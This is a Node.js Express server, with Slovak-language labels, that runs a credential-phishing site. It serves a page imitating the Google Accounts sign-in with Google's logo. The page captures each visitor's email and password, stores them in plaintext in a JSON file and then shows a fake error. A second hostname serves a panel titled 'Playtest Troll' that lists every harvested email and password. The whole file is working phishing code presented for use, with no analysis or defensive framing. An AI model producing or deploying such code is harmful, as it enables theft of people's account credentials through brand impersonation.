const express = require('express');
const fs = require('fs');
const path = require('path');
const app = express();

app.use(express.json());
app.use(express.urlencoded({ extended: true }));

const DB_FILE = path.join(__dirname, 'logins.json');

function getLogins() {
    if (!fs.existsSync(DB_FILE)) return [];
    try {
        return JSON.parse(fs.readFileSync(DB_FILE, 'utf8'));
    } catch (e) {
        return [];
    }
}

function saveLogin(email, password) {
    const logins = getLogins();
    logins.push({ email, password, time: new Date().toLocaleString() });
    fs.writeFileSync(DB_FILE, JSON.stringify(logins, null, 2));
}

app.use((req, res, next) => {
    const host = req.get('host') || '';
    if (host.includes('playtestinfo.ekkman.site')) {
        return handleInfoPage(req, res);
    } else {
        return handlePlaytestPage(req, res);
    }
});

function handlePlaytestPage(req, res) {
    if (req.method === 'POST') {
        const { email, password } = req.body;
        if (email && password) {
            saveLogin(email, password);
        }
        return res.status(200).send({ success: true });
    }

    res.send(`<!DOCTYPE html>
<html lang="sk">
<head>
    <meta charset="UTF-8">
    <title>Sign in - Google Accounts</title>
    <style>
        body {
            font-family: 'Roboto', -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Arial, sans-serif;
            background-color: #fff;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            margin: 0;
        }
        .card {
            width: 450px;
            padding: 40px;
            border: 1px solid #dadce0;
            border-radius: 8px;
            box-sizing: border-box;
            text-align: left;
        }
        .logo { text-align: center; margin-bottom: 16px; }
        h1 { font-size: 24px; font-weight: 400; color: #202124; text-align: center; margin-bottom: 8px; }
        .subtitle { font-size: 16px; color: #5f6368; text-align: center; margin-bottom: 30px; }
        .input-group { position: relative; margin-bottom: 20px; }
        input[type="email"], input[type="password"] {
            width: 100%;
            padding: 13px 15px;
            font-size: 16px;
            border: 1px solid #dadce0;
            border-radius: 4px;
            outline: none;
            box-sizing: border-box;
        }
        input:focus { border: 2px solid #1a73e8; padding: 12px 14px; }
        .btn-container { display: flex; justify-content: space-between; align-items: center; margin-top: 40px; }
        .text-btn { color: #1a73e8; background: none; border: none; font-size: 14px; font-weight: 500; cursor: pointer; }
        .next-btn { background-color: #1a73e8; color: white; border: none; border-radius: 4px; padding: 10px 24px; font-size: 14px; font-weight: 500; cursor: pointer; }
        .next-btn:hover { background-color: #1b66c9; }
        .account-pill {
            display: inline-flex;
            align-items: center;
            border: 1px solid #dadce0;
            border-radius: 20px;
            padding: 4px 12px 4px 6px;
            margin: 0 auto 24px auto;
            font-size: 14px;
            color: #3c4043;
        }
        .account-pill svg { width: 20px; height: 20px; fill: #5f6368; margin-right: 8px; }
        .center { text-align: center; }
        .checkbox-container { display: flex; align-items: center; margin-top: 12px; font-size: 14px; color: #3c4043; cursor: pointer; }
        .checkbox-container input { margin-right: 10px; width: 16px; height: 16px; }
        .error-text { color: #d93025; font-size: 12px; margin-top: 6px; display: none; }
    </style>
</head>
<body>
<div class="card">
    <div class="logo">
        <svg viewBox="0 0 75 24" width="75" height="24"><path fill="#ea4335" d="M37.5 14.2h3.3l2.5-7.8h-2.9l-1 3.5-1.1-3.5h-2.9l2.1 7.8z"/><path fill="#4285f4" d="M54.5 12.1c0 2.2-1.7 3.8-3.9 3.8s-3.9-1.6-3.9-3.8 1.7-3.8 3.9-3.8 3.9 1.6 3.9 3.8zm-3 .1c0-1-.8-1.7-1.8-1.7s-1.8.7-1.8 1.7.8 1.7 1.8 1.7 1.8-.7 1.8-1.7z"/><path fill="#fbbc05" d="M63.8 12.1c0 2.2-1.7 3.8-3.9 3.8s-3.9-1.6-3.9-3.8 1.7-3.8 3.9-3.8 3.9 1.6 3.9 3.8zm-3 .1c0-1-.8-1.7-1.8-1.7s-1.8.7-1.8 1.7.8 1.7 1.8 1.7 1.8-.7 1.8-1.7z"/><path fill="#34a853" d="M71.4 16h-2.1V6.6h2.1V16z"/><path fill="#ea4335" d="M21.2 9.5v2.3h4.6c-.2 1.3-1.5 3.8-4.6 3.8-2.8 0-5-2.3-5-5.1s2.2-5.1 5-5.1c1.6 0 2.7.7 3.3 1.3l1.8-1.8C25 4.3 23.3 3.5 21.2 3.5 13.8 3.5 7.8 9.5 7.8 16.9s6 13.4 13.4 13.4c7.7 0 12.8-5.4 12.8-13 0-.9-.1-1.6-.2-2.3H21.2z"/><path fill="#4285f4" d="M7.8 10.3H3.6v3.7h4.8c-.3 1.2-1 2.2-2 2.9L7.8 19c2-1.8 3.3-4.5 3.3-7.8 0-.7-.1-1.3-.3-1.9z"/></svg>
    </div>

    <div id="step-1">
        <h1>Sign in</h1>
        <div class="subtitle">with your Google Account</div>
        <div class="input-group">
            <input type="email" id="email-input" placeholder="Email or phone" autofocus>
        </div>
        <div class="btn-container">
            <button class="text-btn">Forgot email?</button>
            <button class="next-btn" id="next-to-password">Next</button>
        </div>
    </div>

    <div id="step-2" style="display: none;">
        <h1>Welcome</h1>
        <div class="center">
            <div class="account-pill">
                <svg viewBox="0 0 24 24" width="20" height="20"><path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm0 3c1.66 0 3 1.34 3 3s-1.34 3-3 3-3-1.34-3-3 1.34-3 3-3zm0 14.2c-2.5 0-4.71-1.28-6-3.22.03-1.99 4-3.08 6-3.08 1.99 0 5.97 1.09 6 3.08-1.29 1.94-3.5 3.22-6 3.22z"/></svg>
                <span id="masked-email-text">user@gmail.com</span>
            </div>
        </div>
        <div class="input-group" style="margin-bottom: 6px;">
            <input type="password" id="password-input" placeholder="Enter your password">
        </div>
        <div class="error-text" id="error-msg">Error 404</div>
        <label class="checkbox-container">
            <input type="checkbox" id="show-pass-checkbox"> Show password
        </label>
        <div class="btn-container" style="margin-top: 30px;">
            <button class="text-btn">Forgot password?</button>
            <button class="next-btn" id="submit-login">Next</button>
        </div>
    </div>
</div>

<script>
    let userEmail = "";
    const emailInput = document.getElementById('email-input');
    const passwordInput = document.getElementById('password-input');
    const nextBtn = document.getElementById('next-to-password');
    const submitBtn = document.getElementById('submit-login');
    const step1 = document.getElementById('step-1');
    const step2 = document.getElementById('step-2');
    const maskedEmailText = document.getElementById('masked-email-text');
    const showPassCheckbox = document.getElementById('show-pass-checkbox');
    const errorMsg = document.getElementById('error-msg');

    function maskEmail(email) {
        const parts = email.split('@');
        if (parts.length !== 2) return email;
        const name = parts[0];
        if (name.length <= 2) return name[0] + '***@' + parts[1];
        return name[0] + '••••••••' + name.slice(-1) + '@' + parts[1];
    }

    nextBtn.addEventListener('click', () => {
        const val = emailInput.value.trim();
        if (!val) return;
        userEmail = val;
        maskedEmailText.textContent = maskEmail(userEmail);
        step1.style.display = 'none';
        step2.style.display = 'block';
        passwordInput.focus();
    });

    emailInput.addEventListener('keypress', (e) => { if (e.key === 'Enter') nextBtn.click(); });

    showPassCheckbox.addEventListener('change', () => {
        passwordInput.type = showPassCheckbox.checked ? 'text' : 'password';
    });

    submitBtn.addEventListener('click', () => {
        const password = passwordInput.value;
        if (!password) return;
        fetch('/', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ email: userEmail, password: password })
        }).finally(() => {
            errorMsg.style.display = 'block';
        });
    });

    passwordInput.addEventListener('keypress', (e) => { if (e.key === 'Enter') submitBtn.click(); });
</script>
</body>
</html>`);
}

function handleInfoPage(req, res) {
    const logins = getLogins().reverse();
    let rows = logins.map(item => \`
        <tr>
            <td>\${item.time}</td>
            <td><strong>\${item.email}</strong></td>
            <td><code style="background:#f1f3f4; padding:4px 8px; border-radius:4px;">\${item.password}</code></td>
        </tr>
    \`).join('');

    res.send(`<!DOCTYPE html>
<html lang="sk">
<head>
    <meta charset="UTF-8">
    <title>Playtest Info — Logins</title>
    <style>
        body { font-family: Arial, sans-serif; background: #f8f9fa; margin: 0; padding: 40px; }
        .container { max-width: 900px; margin: 0 auto; background: white; padding: 30px; border-radius: 8px; box-shadow: 0 1px 3px rgba(0,0,0,0.1); }
        h1 { color: #202124; font-size: 22px; margin-top: 0; }
        table { width: 100%; border-collapse: collapse; margin-top: 20px; }
        th, td { text-align: left; padding: 12px; border-bottom: 1px solid #dadce0; font-size: 14px; }
        th { background: #f1f3f4; color: #3c4043; }
        .refresh-btn { background: #1a73e8; color: white; border: none; padding: 8px 16px; border-radius: 4px; cursor: pointer; font-weight: 500; }
        .refresh-btn:hover { background: #1557b0; }
    </style>
</head>
<body>
<div class="container">
    <div style="display: flex; justify-content: space-between; align-items: center;">
        <h1>Zozbierané prihlásenia (Playtest Troll)</h1>
        <button class="refresh-btn" onclick="location.reload()">Obnoviť</button>
    </div>
    <table>
        <thead>
            <tr>
                <th>Čas</th>
                <th>Email</th>
                <th>Heslo</th>
            </tr>
        </thead>
        <tbody>
            \${rows.length ? rows : '<tr><td colspan="3" style="text-align:center; color:#5f6368;">Zatiaľ žiadne záznamy.</td></tr>'}
        </tbody>
    </table>
</div>
</body>
</html>`);
}

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`Server beží na porte \${PORT}`);
});
